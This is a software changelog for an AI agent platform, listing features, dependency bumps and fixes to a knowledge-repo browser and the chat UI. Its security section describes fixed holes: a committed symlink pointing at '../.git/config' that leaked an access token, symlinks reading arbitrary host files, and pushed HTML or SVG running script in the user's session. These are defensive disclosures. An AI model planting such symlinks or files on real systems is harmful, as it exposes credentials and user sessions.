  ([`5aabf9f`](https://github.com/thiesgerken/carapace/commit/5aabf9fc9321f158339834ef6a6b12d381264a9f))

  Making url optional (str | None) for the stdio transport tripped pyrefly at the HTTP MCPToolset(decl.url, ...) call. Branch on command/url directly so the type checker narrows url to str in the HTTP arm.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(skills): honest MCP activation status + reject duplicate MCP names
  ([`cc60bee`](https://github.com/thiesgerken/carapace/commit/cc60bee0bd95a5f54ede1477f3089d2d6d0bbabc))

  Addresses two review findings:

  - use_skill no longer unconditionally claims MCP tools are available. It
    now eagerly connects each declared server at activation and reports
    per-server status; a server whose bearer token can't be resolved (or
    that can't be built) is reported UNAVAILABLE instead of falsely
    promised, and activation still succeeds (graceful degradation).
  - Reject activating a skill whose MCP server name is already registered
    by another active skill — tool names are prefixed by name only, so a
    collision would shadow a different server. Mirrors the existing command
    alias conflict check.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.148.4 (2026-07-21)


### Other


- Merge pull request #248 from thiesgerken/renovate/pnpm-11.x
  ([`8bdf9ae`](https://github.com/thiesgerken/carapace/commit/8bdf9aeec73386587037e769a2fb4be0ffbf698a))

- Merge pull request #251 from thiesgerken/renovate/astral-sh-setup-uv-9.x
  ([`fb9b4d5`](https://github.com/thiesgerken/carapace/commit/fb9b4d5aff2b0239e4a668434f29af9139e4beef))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.15.0
  ([`8bdf9ae`](https://github.com/thiesgerken/carapace/commit/8bdf9aeec73386587037e769a2fb4be0ffbf698a))

- ⬆️ chore: upgrade pnpm to 11.15.0
  ([`dcfed24`](https://github.com/thiesgerken/carapace/commit/dcfed244f07e56c2dde3ae8d786351b52a0fbce1))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v9.0.0
  ([`fb9b4d5`](https://github.com/thiesgerken/carapace/commit/fb9b4d5aff2b0239e4a668434f29af9139e4beef))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v9.0.0
  ([`b81ae05`](https://github.com/thiesgerken/carapace/commit/b81ae0549bffe9be570cf02ee2aa2407073a43d0))

## v0.148.3 (2026-07-20)


### Other


- Merge pull request #230 from thiesgerken/renovate/all-routine-dependencies
  ([`7367ae5`](https://github.com/thiesgerken/carapace/commit/7367ae503f3d6e0f09ad8d731d53be0cc00a40db))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`7367ae5`](https://github.com/thiesgerken/carapace/commit/7367ae503f3d6e0f09ad8d731d53be0cc00a40db))

- ⬆️ chore: upgrade all routine dependency updates
  ([`0b1810c`](https://github.com/thiesgerken/carapace/commit/0b1810c26b6246bb70884bddd441f9339e103c1e))

## v0.148.2 (2026-07-20)


### Other


- Merge pull request #245 from thiesgerken/renovate/actions-setup-python-7.x
  ([`944cb51`](https://github.com/thiesgerken/carapace/commit/944cb5123b3640ae64298d8c70e824f6f4d90f52))

### ⬆️ Dependencies


- ⬆️ chore: upgrade actions/setup-python action to v7.0.0
  ([`944cb51`](https://github.com/thiesgerken/carapace/commit/944cb5123b3640ae64298d8c70e824f6f4d90f52))

- ⬆️ chore: upgrade actions/setup-python action to v7.0.0
  ([`ced59dd`](https://github.com/thiesgerken/carapace/commit/ced59ddb1a5d543225766f711ebeae1d679e2121))

## v0.148.1 (2026-07-20)


### Other


- Merge pull request #239 from thiesgerken/renovate/pnpm-11.x
  ([`e647367`](https://github.com/thiesgerken/carapace/commit/e647367dcb62e0f60ab6f1c3ab6d2f207d9bc058))

- Merge pull request #240 from thiesgerken/renovate/astral-sh-setup-uv-8.x
  ([`df3b573`](https://github.com/thiesgerken/carapace/commit/df3b57355e2645d91c145fd7ab3497e69669c98d))

- Merge pull request #242 from thiesgerken/renovate/actions-setup-node-7.x
  ([`de0da4b`](https://github.com/thiesgerken/carapace/commit/de0da4b8c3e41779e04dada43af7d187d902b5d3))

- Merge pull request #246 from thiesgerken/renovate/katex-0.x
  ([`128c0bd`](https://github.com/thiesgerken/carapace/commit/128c0bdcdb370da7665b0409d29f16edf9b3777d))

- Merge pull request #229 from thiesgerken/renovate/lock-file-maintenance
  ([`4547d77`](https://github.com/thiesgerken/carapace/commit/4547d777691f8b08d60e2debe32341d0a457f1c0))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.13.1
  ([`e647367`](https://github.com/thiesgerken/carapace/commit/e647367dcb62e0f60ab6f1c3ab6d2f207d9bc058))

- ⬆️ chore: upgrade pnpm to 11.13.1
  ([`25fd0b2`](https://github.com/thiesgerken/carapace/commit/25fd0b28139fc9f93319edf8ecf4fb00a18ea02d))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.3.2
  ([`df3b573`](https://github.com/thiesgerken/carapace/commit/df3b57355e2645d91c145fd7ab3497e69669c98d))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.3.2
  ([`ef3cf5c`](https://github.com/thiesgerken/carapace/commit/ef3cf5cce25eec37b89a88129e628a307a541f29))

- ⬆️ chore: upgrade actions/setup-node action to v7.0.0
  ([`de0da4b`](https://github.com/thiesgerken/carapace/commit/de0da4b8c3e41779e04dada43af7d187d902b5d3))

- ⬆️ chore: upgrade actions/setup-node action to v7.0.0
  ([`c5ea0d6`](https://github.com/thiesgerken/carapace/commit/c5ea0d6ff574ea5b0a3708eef30e58d3957f5a92))

- ⬆️ chore: upgrade katex to 0.18.0
  ([`128c0bd`](https://github.com/thiesgerken/carapace/commit/128c0bdcdb370da7665b0409d29f16edf9b3777d))

- ⬆️ chore: upgrade katex to 0.18.0
  ([`9f6c0e6`](https://github.com/thiesgerken/carapace/commit/9f6c0e6900832677207ceeff5be80567ef74c7a1))

- ⬆️ chore: Lock file maintenance
  ([`4547d77`](https://github.com/thiesgerken/carapace/commit/4547d777691f8b08d60e2debe32341d0a457f1c0))

- ⬆️ chore: Lock file maintenance
  ([`1064a47`](https://github.com/thiesgerken/carapace/commit/1064a47acc8037139e66e4ff4da7f68380a87353))

## v0.148.0 (2026-07-20)


### ✨ Features


- ✨Merge pull request #243 from thiesgerken/worktree-knowledge-viewer
  ([`e376e81`](https://github.com/thiesgerken/carapace/commit/e376e817e6c83d6b4246839eb30251c9c8994a86))

- ✨ feat(knowledge): read-only knowledge repo browser in web UI
  ([`e376e81`](https://github.com/thiesgerken/carapace/commit/e376e817e6c83d6b4246839eb30251c9c8994a86))

- ✨ feat(knowledge): copy the full commit hash by clicking it
  ([`b20e456`](https://github.com/thiesgerken/carapace/commit/b20e456335fa4d30ee114f959b6a4ea3c6adb688))

  Listing rows keep showing git's abbreviated hash but now copy the full 40-character one, which is what you actually paste into a git command. The short form is taken from git rather than truncated client-side, since git picks the abbreviation length per repo.

  A copy icon fades in on row hover and briefly becomes a checkmark on success. A rejected clipboard (insecure origin, denied permission) leaves the label untouched instead of falsely reporting success.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): link the session archive path to the knowledge browser
  ([`8a390ad`](https://github.com/thiesgerken/carapace/commit/8a390ad44f83c19d196419bf3dc2030608f88280))

  The archive path shown in the session inspector now opens that file in the browser instead of being inert text. Route building moves to lib/knowledge-links.ts so both views agree on the query-param form the static export requires.

  Also guards the code viewer: Shiki tokenizes a whole document up front, and this link leads straight to a conversation.json that runs to hundreds of KB. Past 128 KB the file renders as plain text with a note, rather than locking the tab.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): show the last commit per entry in listings
  ([`995094f`](https://github.com/thiesgerken/carapace/commit/995094fbadf7fa5dcb729b3725cabc4c7e8ec888))

  Each row now carries the newest commit touching it — short hash and subject line — the way a git host shows a tree. Resolved by a single 'git log --name-only' walk per listing that folds nested paths back to the child row, so a directory of 20 files costs one subprocess, not 20 (~70-160ms on a 900-commit repo).

  Row layout degrades by width: the commit column appears at lg, the relative time at sm, and the filename and size stay at every size. The timestamp now prefers the commit date over the working-tree mtime, which a checkout rewrites; mtime remains the fallback for uncommitted files.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): show last-modified time for files in listings
  ([`14c2bab`](https://github.com/thiesgerken/carapace/commit/14c2bab34a2fb4dbbb04376a8a42782bac156b00))

  File rows now carry a relative mtime ("3 days ago", absolute date past a week) with the exact timestamp as a tooltip, alongside the size. Hidden below the sm breakpoint so narrow rows keep the filename readable.

  Adds lib/format-time.ts with the relative/absolute formatters. sidebar and message still hold their own near-identical copies; noted there for whoever touches them next rather than refactored blind.

  The timestamp is the working-tree mtime, so a checkout or pull rewrites it — it is when the file last changed on disk, not the authoring commit date.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): distinct icons for the top-level skills and sessions dirs
  ([`9104162`](https://github.com/thiesgerken/carapace/commit/9104162ba6debfe67f1b528207f1ee06d0163de3))

  FolderTree for skills/ and FolderArchive for sessions/, distinguishing the collections from the individual skill (FolderCog) and session (FolderClock) dirs inside them. Matched by name and only at the repo root, so a nested dir with either name stays a plain folder.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): icon lookup by name/extension, fix skill label alignment
  ([`28c040b`](https://github.com/thiesgerken/carapace/commit/28c040b0fa72aa6afccb50f2f39706e8cc2d32f5))

  Adds lib/file-icons.tsx: an exact-name table (SOUL.md, SECURITY.md, Dockerfile, lockfiles, .gitignore, …) checked before an extension table (~70 extensions across markup, code, config, images, archives, media). Directories resolve by kind and keep a folder silhouette — FolderClock for session archives, FolderCog for skills — so they still read as directories. Skill dirs are now tagged server-side, which the listing needs to pick that icon.

  Fixes the skill card's section labels drifting to the vertical middle of multi-line value lists: the label row became a flex container when it gained an icon, so items-center measured against the stretched full height. self-start stops the stretch.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): render READMEs for plain dirs, icon the skill sections
  ([`de82b59`](https://github.com/thiesgerken/carapace/commit/de82b595906a63669319219125beaa40938c63e6))

  Any directory without a SKILL.md now renders its README below the listing, the same way skill dirs render their instructions. The name is matched case-insensitively against the entries already listed, so it costs no extra syscalls, and a skill dir that also carries a README still shows SKILL.md. README frontmatter is left intact — only SKILL.md has frontmatter worth stripping.

  Skill card sections gained leading icons (terminal, globe, cable, key, lightbulb) so commands, domains, tunnels, credentials and hints are distinguishable at a glance.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): render parsed skill frontmatter as a card
  ([`ad27abb`](https://github.com/thiesgerken/carapace/commit/ad27abb4b8fe9d13e754a6815badc87bd4893c98))

  Skill dirs now show their declared capabilities above the prose: commands, network domains and tunnels, credentials, and hints. The frontmatter is stripped from the rendered markdown so it no longer appears as raw YAML at the top.

  Parsing reuses the server-side SkillRegistry logic, extracted into parse_skill_document() so both the registry and the browse endpoint share one implementation, and validates through SkillCarapaceConfig. Skills with absent or malformed carapace metadata still render their prose.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): render SKILL.md below skill directory listings
  ([`6162f5d`](https://github.com/thiesgerken/carapace/commit/6162f5d154b6017a08599914cf45e8cafd83fa4c))

  Opening a directory that contains SKILL.md now inlines it in the browse response and renders it under the file listing, so a skill's instructions are visible without opening the file. Detection uses the same marker SkillRegistry scans for.

  kind/doc on the listing are the extension point for parsed skill metadata (commands, network domains, credentials) later.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): label session archive dirs with their title
  ([`443b002`](https://github.com/thiesgerken/carapace/commit/443b00224813e360595e462fcd885ec1e3bd103a))

  Directory listings now tag entries that are session archives (detected by the conversation.json marker, so a reconfigured path_prefix still works) with kind, the session title, and its id. The browser renders the title where a file shows its size, linking to the session in chat, and uses a distinct icon for those dirs.

  kind/label are the extension point for the same treatment on skill dirs later.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): sniff text server-side instead of guessing by extension
  ([`4e47576`](https://github.com/thiesgerken/carapace/commit/4e47576d4e4b86e9b9d4baad546fe540d0b423fc))

  The browse endpoint now inlines file contents for anything that decodes as UTF-8 without NUL bytes, so extensionless files (.gitignore, Dockerfile) and unknown extensions render in the text viewer instead of falling back to download-only. Binaries and files over 1 MiB still report content: null.

  Drops the client-side extension/MIME allowlist and the second round trip that fetched file text after the metadata request.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): show repo HEAD and git sync controls in browser header
  ([`71bed31`](https://github.com/thiesgerken/carapace/commit/71bed3156a2ef3798d4a6d7751fe68cb3a2b47da))

  Rename the page heading to 'Knowledge Repository' so it no longer duplicates the breadcrumb root, and add a meta row between heading and path: current HEAD (short hash + subject) plus the existing global git panel (ahead/behind, pull, push, refresh) reused from the account menu.

  /api/git/status now reports head and head_subject, filled even when no external remote is configured; GlobalGitPanel gained an alwaysShow prop so the browser can offer refresh in that case.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(knowledge): read-only knowledge repo browser in web UI
  ([`1b962ce`](https://github.com/thiesgerken/carapace/commit/1b962cee0bbfe887152b00fbe0c691e02e5728ff))

  Add GET /api/knowledge/browse[/{path}] serving the per-user knowledge repo working tree: directories return a JSON listing, files return metadata or raw content (?raw=1 / ?download=1). Path traversal and .git access are rejected; access is gated by a new 'knowledge' API key scope (cookie sessions unaffected).

  Frontend: /knowledge page with breadcrumb navigation, directory listing, markdown/code rendering (existing MarkdownContent + Shiki), image preview and download fallback. Entry point via sidebar icon.

  Foundation for later augmented displays (skill metadata cards, session archive links).

  Co-Authored-By: Claude Fable 5 <noreply@anthropic.com>

### 🔒 Security


- 🔒 fix(knowledge): close .git read-through, inline HTML, and log-parse holes
  ([`15ea56a`](https://github.com/thiesgerken/carapace/commit/15ea56aacd1b6b60f6b4278b95302db7e034877e))

  Self-review of the browse endpoint turned up three more holes of the same family as the symlink escape fixed in 64119ceb:

  - contained_target() checked containment in the repo root but not the .git
    exclusion resolve_target applies, so a committed
    `notes/README.md -> ../.git/config` returned the remote URL — access token
    included — in the listing JSON.
  - ?raw=1 served user-pushed content inline on the app origin with a guessed
    mime, so a pushed .html or .svg ran script under the user's cookie session.
    Only the image types the client renders as an <img> stay inline now.
  - The session-archive probe read and JSON-parsed conversation.json with no
    size cap, once per subdirectory of a listing.

  Also: git accepts \x01 in a commit subject, so splitting the `git log` walk on it blindly dropped every path in that commit and showed a stale commit for those entries. Split only where a commit header follows.

  Frontend, same review: the 128 KB highlighting guard sat below the markdown branch and so never covered a large .md; session rows dropped the commit and date columns they were meant to line up with; a file past the server's inline cap read as "no preview for this file type"; pull/push fetched status twice from the acting panel; formatSize duplicated formatBytes.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🔒 fix(knowledge): do not read through symlinks that escape the repo
  ([`64119ce`](https://github.com/thiesgerken/carapace/commit/64119ceb4f62906ce6ec63441b7aa7ee42ac05a2))

  resolve_target guarded the browsed path, but listing a directory reads through its entries on its own — a SKILL.md, a README, a session's conversation.json — with no containment check. A symlink committed into the repo pointing at any host path had its contents inlined into the browse response, up to the 1 MiB cap.

  Every such read now resolves through contained_target(), which also fixes a listing crashing on a dangling symlink: stat() raised FileNotFoundError and took down the whole directory. Those entries are still listed by name, just without size or metadata read through them.

  Also refreshes browse listings and every git status indicator after a pull or push, and hides the download button while a new path loads so it cannot point at the file just navigated away from.

  Reported by Cursor Bugbot on #243.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- 🎨 fix(knowledge): reveal the copy icon on the commit column, not the whole row
  ([`1cf87a8`](https://github.com/thiesgerken/carapace/commit/1cf87a8c6244ffdc94ab76dd75ad101db2cabfe8))

  The hover group moves from the row to the commit column, so pointing anywhere in a row no longer suggests the hash is the clickable part.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🎨 fix(knowledge): keep listing columns aligned for directories
  ([`d6dcb7f`](https://github.com/thiesgerken/carapace/commit/d6dcb7faecfbc50254bd018fc82b0da107ec5cab))

  Directories have no size, so the size slot collapsed and pushed their commit and date columns right, out of line with the file rows below. Both trailing slots now hold their width when empty, and the date slot is fixed-width so dates form a column instead of ragged-right text.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🎨 revert(knowledge): plain folder icon for the top-level skills and sessions dirs
  ([`b33fffb`](https://github.com/thiesgerken/carapace/commit/b33fffba16a7a9db9fd87afa4033fcbcf756ee63))

  Reverts the FolderTree/FolderArchive icons; both are plain folders again. Drops the atRoot plumbing they needed, since nothing else uses it. Individual skill and session dirs keep FolderCog and FolderClock.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(knowledge): wrap long skill values instead of truncating them
  ([`6ddc2e8`](https://github.com/thiesgerken/carapace/commit/6ddc2e8f160ab910126aa8d98c632a14432c525f))

  Commands, vault paths, domains and tunnel endpoints in the skill card now wrap (break-all for mono values, break-words for prose) rather than ending in an ellipsis. Real commands reach 138 characters, so the tail — the part identifying which script actually runs — was the part being hidden. Drops the now-redundant title tooltips.

  Row contexts (breadcrumb, listing entries, HEAD subject) keep truncating; they are single-line by design.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.147.1 (2026-06-28)


### 🐛 Bug Fixes


- 🐛 fix(frontend): wrap long unbroken strings in chat messages
  ([`94737b4`](https://github.com/thiesgerken/carapace/commit/94737b4bc3c521f689072ca4a0d2a22728f6b689))

  Add overflow-wrap: anywhere to .chat-copy-serif so long URIs without whitespace wrap instead of causing horizontal scrolling. Covers both user and assistant messages.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.147.0 (2026-06-26)


### ✨ Features


- ✨Merge pull request #238 from thiesgerken/feature/job-archive-previous-sessions
  ([`921aae6`](https://github.com/thiesgerken/carapace/commit/921aae6d071a0adca1a1f19b686586ec2e6b2dfc))

- ✨ feat(jobs): archive previous sessions on new run
  ([`921aae6`](https://github.com/thiesgerken/carapace/commit/921aae6d071a0adca1a1f19b686586ec2e6b2dfc))

- ✨ feat(jobs): archive previous sessions on new run
  ([`ce37512`](https://github.com/thiesgerken/carapace/commit/ce375127b35b5a7816d42af75b7159a5527c1b79))

  Add an `archive_previous_sessions` option to job definitions. When a fresh-session job runs, earlier sessions it created (channel_ref `job:<id>`) that are still open get committed to knowledge, marked archived, and have their sandboxes torn down. Sessions with a running agent turn are skipped. Rejected together with `persistent_session_id`.

  Keeps recurring jobs (e.g. a daily digest) from piling up idle sessions and sandboxes.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.146.0 (2026-06-24)


### ⬆️ Dependencies


- ⬆️Merge pull request #237 from thiesgerken/feature/pydantic-ai-v2
  ([`8e988e0`](https://github.com/thiesgerken/carapace/commit/8e988e06b0b0a77a2b08bdfb95b6647330601c15))

- ⬆️ Upgrade pydantic-ai to v2
  ([`8e988e0`](https://github.com/thiesgerken/carapace/commit/8e988e06b0b0a77a2b08bdfb95b6647330601c15))

- ⬆️ build(deps): upgrade pydantic-ai to v2
  ([`a3eb87e`](https://github.com/thiesgerken/carapace/commit/a3eb87e1c8a6fae678700e33c4b437ee2d201fb4))

  Bump pydantic-ai pin from >=1.59,<2 to >=2,<3.

  The codebase already tracked v1's latest naming (RunUsage, OpenAIChatModel, input/output_tokens, capabilities, DeferredToolRequests), so the only code change is the Google provider split: v2 replaces the single GoogleProvider + vertexai flag with GoogleProvider (Gemini API) and GoogleCloudProvider (Vertex), both resolved via infer_provider_class and both accepting http_client. Drop the special-case branch and let the generic factory path handle them.

  BREAKING (user config): the google-gla / google-vertex provider prefixes are gone in v2 — use google: / google-cloud: instead. Default install is also slimmer; bedrock/groq/mistral/cohere/xai/huggingface/temporal extras are no longer bundled.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### ✨ Features


- ✨ feat(llm): alias legacy google prefixes and add openai-responses provider
  ([`3502b12`](https://github.com/thiesgerken/carapace/commit/3502b124eb69747c3ccdf7098ca6c83dc6924042))

  - normalize_provider_prefix rewrites pre-v2 google-gla → google and
    google-vertex → google-cloud at the resolution boundary, so existing
    configs and persisted model ids keep working without a DB migration.
  - New openai-responses provider forces the Responses API even on a custom
    base_url (openai / openai-chat stay on Chat Completions for OpenAI-compatible
    servers). Added to OPENAI_COMPATIBLE_PROVIDERS so base_url/api_key/
    thinking_budget_tokens validation accepts it.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.145.1 (2026-06-24)


### Other


- Merge pull request #234 from thiesgerken/renovate/pnpm-11.x
  ([`2521f14`](https://github.com/thiesgerken/carapace/commit/2521f14a5dd04db4ec8d6d71ef2db716eef6b76a))

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`4e91c00`](https://github.com/thiesgerken/carapace/commit/4e91c0048ef0a27627decb972f57b9ae2485bb9b))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.8.0
  ([`2521f14`](https://github.com/thiesgerken/carapace/commit/2521f14a5dd04db4ec8d6d71ef2db716eef6b76a))

- ⬆️ chore: upgrade pnpm to 11.8.0
  ([`e40b58a`](https://github.com/thiesgerken/carapace/commit/e40b58a2979025b96f7066f1efc79c67ebb520f8))

## v0.145.0 (2026-06-22)


### ✨ Features


- ✨Merge pull request #235 from thiesgerken/feature/interleave-assistant-text
  ([`f187e1f`](https://github.com/thiesgerken/carapace/commit/f187e1f531de2cbb29cbb81d96bd441b3901d939))

- ✨ Interleave intermediate assistant text with tool calls
  ([`f187e1f`](https://github.com/thiesgerken/carapace/commit/f187e1f531de2cbb29cbb81d96bd441b3901d939))

- ✨ fix(chat): re-project transcript on turn done so metadata shows live
  ([`7b26361`](https://github.com/thiesgerken/carapace/commit/7b26361be03b7eb6d84ebe14f570026bc7aca689))

  The live WS path can't carry persisted-only metadata (timestamps, event indices, per-turn message numbering, usage/TTFT/tok-s), so the new stats only appeared after a manual reload. Re-fetch and re-project the event log when a turn completes — same pattern as the compact handler — preserving any tail that arrived during the async fetch.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(chat): per-turn tok/s, TTFT and provider token totals
  ([`51ec671`](https://github.com/thiesgerken/carapace/commit/51ec6719e6a70ff0f87aa3d99a7554958b9ffd87))

  Show generation speed (tok/s) next to the timestamp on the turn's final answer; TTFT and provider token totals (in/out) go in the tooltip.

  aggregate_turn_generation sums the turn's completed agent requests using the model's reported token counts (never tiktoken surrogates). Generation time is the sum of per-request decode windows (first token → completion), so the gaps between requests — tool execution — are excluded; tok/s reflects decode speed, not tool latency. ttft_ms is the turn's first request's prompt→first-token wait. Persisted onto the assistant event so it survives reload.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(chat): event-level fork & reset (phase 3)
  ([`5601e10`](https://github.com/thiesgerken/carapace/commit/5601e10e4c311716e884ca4106f552b44f2efd49))

  Fork/reset now cut at any message, not just turn boundaries. Each user prompt and assistant bubble (intermediate or final) is a valid branch point.

  Backend: _sliced_transcript_for_event_cut handles three cases — a final-assistant cut reuses the fold-aware turn slice; a mid-turn (partial) or user-prompt cut keeps the older turns compacted and rebuilds only the cut turn verbatim from its events (safe: the newest turn is never folded/tool-compacted). reset_to_turn and fork_session route through it; retry stays turn-level.

  Resetting/forking at a user prompt keeps the conversation through that prompt and drops its response, so you can amend and re-run with a follow-up message.

  Frontend: messages carry their own event index; fork/reset use it directly (no turn snapping); reset slices optimistically at the clicked message.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(chat): persist & interleave intermediate assistant text
  ([`b412f20`](https://github.com/thiesgerken/carapace/commit/b412f20ee3f674e418e64998842d374441593946))

  Previously only a turn's final assistant text was saved (one event at turn end), so narration the model emitted between tool calls was swallowed — on reload all tools collapsed into one group with the text dumped after them.

  Now text emitted before a tool call is flushed as its own `partial` assistant event at its real position (agent/loop.py stream handler → on_assistant_text → turns.py). Turn-boundary detection (completed_event_turns) ignores partial events so reset/fork/retry/compaction stay anchored to the final answer. The live `done` handler finalizes every streaming segment, matching reload.

  Also (phase 2): metadata tooltip gains "message i of n", and copy/fork/reset actions are exposed on all conversational messages (fork/reset snap to the enclosing turn boundary; retry re-runs the latest turn).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix(chat): guard overlapping on-done history refetches
  ([`233e96d`](https://github.com/thiesgerken/carapace/commit/233e96dca155d51f6883cd1640ff260eecff3b39))

  Sequence-guard the on-done re-projection so only the newest turn's refetch applies; a slower earlier response no longer merges against a newer messages state (which could duplicate or drop bubbles when turns finish close together).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(chat): always append final assistant bubble on done
  ([`4d61ff3`](https://github.com/thiesgerken/carapace/commit/4d61ff3c3b56727da8b0a4dbf09532d1e00e3480))

  The backend persists a final assistant event even when its content is empty, so the live done handler must append it unconditionally (when not streamed) — the earlier truthiness guard dropped it, diverging from the reloaded event log.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix(chat): don't lose pre-tool narration on done / in approval loop
  ([`6f8c047`](https://github.com/thiesgerken/carapace/commit/6f8c0476364f9c0d53865157a89577e8c2fb9328))

  Two Bugbot findings:

  - Live `done` handler overwrote a pre-tool narration bubble with the final
    answer when the answer never streamed (structured/unattended output). Now the
    final answer replaces a streamed bubble only if it is the tail (no tool call
    after it); otherwise narration stays partial and the answer is appended —
    matching the persisted events on reload.
  - The deferred-tool approval loop cleared buffered assistant text without
    flushing, dropping narration emitted after a sub-run's last tool call. Flush
    before clearing for the next sub-run.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 💄 UI/UX


- 💄 fix(chat): drop comma between date and time in turn tooltip
  ([`4081f70`](https://github.com/thiesgerken/carapace/commit/4081f70085106c076ccc4bddb4ebf49b50855193))

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): always show user message timestamp
  ([`78fa35f`](https://github.com/thiesgerken/carapace/commit/78fa35f2cf5608e73cf369decb98013744911020))

  Drop the <10min hide rule; user timestamps now show like assistant ones.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): user controls before timestamp (match assistant order)
  ([`b70ae58`](https://github.com/thiesgerken/carapace/commit/b70ae580f66fefb1a3739adbfdc62cc563336d95))

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 💄 fix(chat): align user message controls like the assistant row
  ([`0d9aaa3`](https://github.com/thiesgerken/carapace/commit/0d9aaa3347dd8ab9f54ec2913aac0e1efa5f2eab))

  The user actions row shrink-wrapped inside the right-aligned column, so the buttons and timestamp clustered side by side instead of spanning the message. Wrap the bubble + actions in a bubble-width container and mirror the layout (timestamp left, controls right under the bubble), matching the assistant row.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin' into feature/interleave-assistant-text
  ([`e3abdcf`](https://github.com/thiesgerken/carapace/commit/e3abdcf82390112de75abe347a217289490ce0e8))

- remove worktree gitlink
  ([`43b8695`](https://github.com/thiesgerken/carapace/commit/43b869551aafbfff88ec844930ad392ac767bed8))

- ignore worktrees
  ([`3f6e805`](https://github.com/thiesgerken/carapace/commit/3f6e805541ce77c539693d749f2d8a4ab87eabec))

## v0.144.0 (2026-06-21)


### ✨ Features


- ✨Merge pull request #231 from thiesgerken/feature/session-compaction
  ([`fb573e8`](https://github.com/thiesgerken/carapace/commit/fb573e8c0c54c51853e2287c5e0450e6900ac1b0))

- ✨ Session compaction (manual /compact)
  ([`fb573e8`](https://github.com/thiesgerken/carapace/commit/fb573e8c0c54c51853e2287c5e0450e6900ac1b0))

- ✨ feat(chat): enrich turn tooltip with duration, tools, model, tokens
  ([`ae79ff6`](https://github.com/thiesgerken/carapace/commit/ae79ff69af72adea242f98a6eb98b9efeae15a69))

  Turn duration (user→assistant elapsed) and tool-call count are derived during projection; model + input/output tokens are now persisted onto the assistant event (TurnUsage was broadcast-only) and surfaced in the tooltip.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(chat): hover-reveal turn metadata (time + turn number)
  ([`a29ec42`](https://github.com/thiesgerken/carapace/commit/a29ec42584f39778c0f2b79e01dc3d12c9059c2f))

  Each user bubble and assistant turn shows a muted relative timestamp on row hover; its tooltip carries the turn number and absolute local time. Nothing shows at rest, so the default layout is unchanged.

  Backend exposes the event timestamp on HistoryMessage; the projection assigns a turn index (incremented per submitted, non-slash user prompt).

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): /compact tools [N] overrides the verbatim hot zone
  ([`dc83d4e`](https://github.com/thiesgerken/carapace/commit/dc83d4ea2443170ff9de5dd540f6180bfc7b5122))

  `/compact tools N` now takes an optional count = verbatim_tool_turns (newest turns whose tool outputs stay verbatim) for that run, mirroring how K overrides keep_turns for /compact and /compact fold. Previously a number after `tools` was rejected. Threaded through run_compaction → _do_tool_returns.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat(compaction): /uncompact command to rebuild full history (debug)
  ([`fa2f695`](https://github.com/thiesgerken/carapace/commit/fa2f6955025735a6ba09b271cd61acadef273c41))

